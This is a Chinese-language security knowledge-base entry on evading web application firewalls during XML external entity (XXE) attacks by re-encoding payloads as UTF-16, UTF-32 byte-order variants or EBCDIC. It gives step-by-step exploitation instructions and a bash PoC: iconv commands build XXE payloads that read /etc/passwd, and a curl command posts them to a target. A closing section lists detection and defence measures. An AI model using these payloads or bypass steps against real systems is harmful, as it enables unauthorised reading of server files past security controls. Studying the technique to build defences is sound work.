---
id: web-generic-xxe-waf-exotic-encoding-bypass
title: XXE WAF 绕过：用 UTF-16／UTF-32 多种字节序／EBCDIC 等奇异编码打乱特征串，绕过单字符集正则与编码支持不全的 WAF 解析器
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-waf-exotic-encoding-bypass
tags:
- web
- xxe
- waf-bypass
- encoding-bypass
- utf-16
- utf-32
- ebcdic
- parser-differential
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1364
  verified_at: '2026-12-18T14:43:15+08:00'
  notes: 已对照原文全文（方法三）核对：UTF-8/UTF-16两变体/UTF-32四变体/EBCDIC编码范围、单字符集正则WAF漏匹配、libxml2仅支持UTF-32BE且不支持BOM等论断与原文一致；PoC为按原文编码范围构造的iconv示例；原文无受影响版本与CVE。
url: /docs/web/generic/xxe/web-generic-xxe-waf-exotic-encoding-bypass/
draft: false
kb_aliases:
- XXE 奇异编码绕过 WAF
- UTF-32 变体绕过 XXE WAF
- EBCDIC XXE 绕过
- XML 编码绕过 WAF
- exotic encoding WAF bypass
---

## 一句话结论

XML 文档可以用 UTF-8、UTF-16（BE/LE）、UTF-32（BE/LE/2143/3412 四种字节序）和 EBCDIC 等多种编码书写；只按单一字符集配置正则的 WAF 匹配不到换编码后的 `<!DOCTYPE`/`<!ENTITY` 等特征串，而成熟 WAF 自带的 XML 解析器也不一定支持全部编码（如 libxml2 只支持 UTF-32BE 一种 UTF-32、且不支持 BOM），挑 WAF 处理不了而应用解析器能处理的编码即可让外部实体绕过检查生效。

## 原理

- XML 规范允许文档使用 UTF-8、UTF-16（BE/LE 两个变体）、UTF-32（BE、LE、2143、3412 四个变体）与 EBCDIC；编码由文档第一个字节（可选 BOM）或 `<?xml encoding=...?>` 声明决定。
- 正则类 WAF 的规则通常只针对一种字符集编写：换成另一种编码后，`<!DOCTYPE`、`<!ENTITY`、`SYSTEM`、`file://` 等的字节序列完全变形（UTF-16 里 ASCII 字符前后夹着 0x00，UTF-32 里每个字符 4 字节，EBCDIC 的字母编码与 ASCII 完全不同），规则匹配不到 → 放行。
- 成熟 WAF 用自己的 XML 解析器预处理文档，但这些解析器并不总能处理全部编码：例如 libxml2 只支持 UTF-32BE 一种 UTF-32，且不支持 BOM；选择其不支持/处理方式不同的编码，WAF 就会解析失败或解析出与后端不同的内容。
- 最终由应用侧解析器按同样的编码声明解码并展开 `<!ENTITY ... SYSTEM "file:///...">`，所以「WAF 看不到」与「后端看得懂」之间的编码差异是绕过成立的原因。

## 触发条件

- 应用解析用户可控 XML，且未禁用 DOCTYPE 与外部实体；
- 前置 WAF 以单字符集正则匹配 XML 特征，或 WAF 的预解析器不支持某些编码（编码支持与后端解析器存在差异）；
- 应用侧解析器支持所选编码（libxml2 系支持 UTF-16BE/LE、EBCDIC、UTF-32BE 等；Java 解析器一般支持 UTF-16/UTF-32 各变体）；
- 请求体可以以原始字节发送（Content-Type 为 `text/xml`/`application/xml`，不经表单字段二次编码）。

## 利用步骤

1. 用 UTF-8 的经典 XXE 载荷确认会被 WAF 拦截。
2. 把整份载荷换成另一种编码（声明与字节一致）：`iconv -f utf-8 -t utf-16be`、`utf-16le`、`utf-32be`、`utf-32le`、`ebcdic-us` 等；UTF-32 的 2143/3412 两种少见字节序需按字节置换自行生成。
3. 以 `Content-Type: application/xml` 原样发送转换后的字节流。
4. 逐个编码尝试；选在 WAF 侧解析失败（放行）或正则漏匹配、但在后端解析器下仍能展开实体（有回显或 OOB 收到回连）的那一种。
5. 若 UTF-16/UTF-32 被 WAF 归一化处理，再试 EBCDIC 或带/不带 BOM 的变体。

## PoC

```bash
# 整份 XML 转 UTF-16BE（无 BOM），声明与实际编码一致
printf '%s' '<?xml version="1.0" encoding="UTF-16BE"?><!DOCTYPE msg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><msg>&xxe;</msg>' \
  | iconv -f utf-8 -t utf-16be > payload_utf16be.xml

# 换成 EBCDIC（声明也写成相同编码名）
printf '%s' '<?xml version="1.0" encoding="ebcdic-us"?><!DOCTYPE msg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><msg>&xxe;</msg>' \
  | iconv -f utf-8 -t ebcdic-us > payload_ebcdic.xml

# UTF-32 变体同理：utf-32be / utf-32le（2143、3412 两种字节序需按字节置换手写）
printf '%s' '<?xml version="1.0" encoding="UTF-32BE"?><!DOCTYPE msg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><msg>&xxe;</msg>' \
  | iconv -f utf-8 -t utf-32be > payload_utf32be.xml

curl -s -X POST --data-binary @payload_utf16be.xml -H 'Content-Type: application/xml' http://target/api/xml
```

说明：`iconv -t utf-16be` 不会自动加 BOM；`utf-32`/`utf-16` 之类别名可能带 BOM，而 libxml2 对带 BOM 的 UTF-32 处理不同，可分别试带/不带 BOM 两种形态。

## 变体与关联

- 变体：UTF-16LE/BE、UTF-32 的 BE/LE/2143/3412、EBCDIC（ebcdic-us）；带/不带 BOM；同一字符集的同义名（UTF-32BE 与 UCS-4BE）。
- 关联：[[web-generic-xxe-utf16be-encoding-filter-bypass]]（应用层上传关键字过滤的 UTF-16BE 绕过案例）、[[web-generic-xxe-waf-mixed-encoding-parser-differential-bypass]]（同一文档混两种编码的进阶版）、[[web-generic-xxe-waf-prolog-whitespace-padding-bypass]]。
- 边界：WAF 先按 BOM/声明解码归一化再检查、或 WAF 只接受 UTF-8/UTF-16 并拒绝其它编码、或 WAF 用与后端相同的解析器且完整支持该编码（两侧解析结果一致）时绕不过；后端解析器本身不支持所选编码（如 Java 不认 EBCDIC）也失败。

## 检测与防御

- WAF 侧：先按 BOM/声明把文档解码为统一内部编码再做规则匹配；对非 UTF-8 的 XML 直接拒绝或强制重编码；
- 应用侧：最根本是禁用 DOCTYPE 与外部实体（`disallow-doctype-decl`、`external-general-entities=false`、`external-parameter-entities=false`、`load-external-dtd=false`）；
- 检测：请求体出现 UTF-16/UTF-32 的 BOM 或 `encoding="UTF-16..."`/`UTF-32...`/`EBCDIC` 声明；Content-Type 的 charset 与 body 声明不一致；非 ASCII 字节为主的 XML 请求；解析异常；
- 审计 WAF 规则时确认规则对大小写、编码与字节序的覆盖范围。
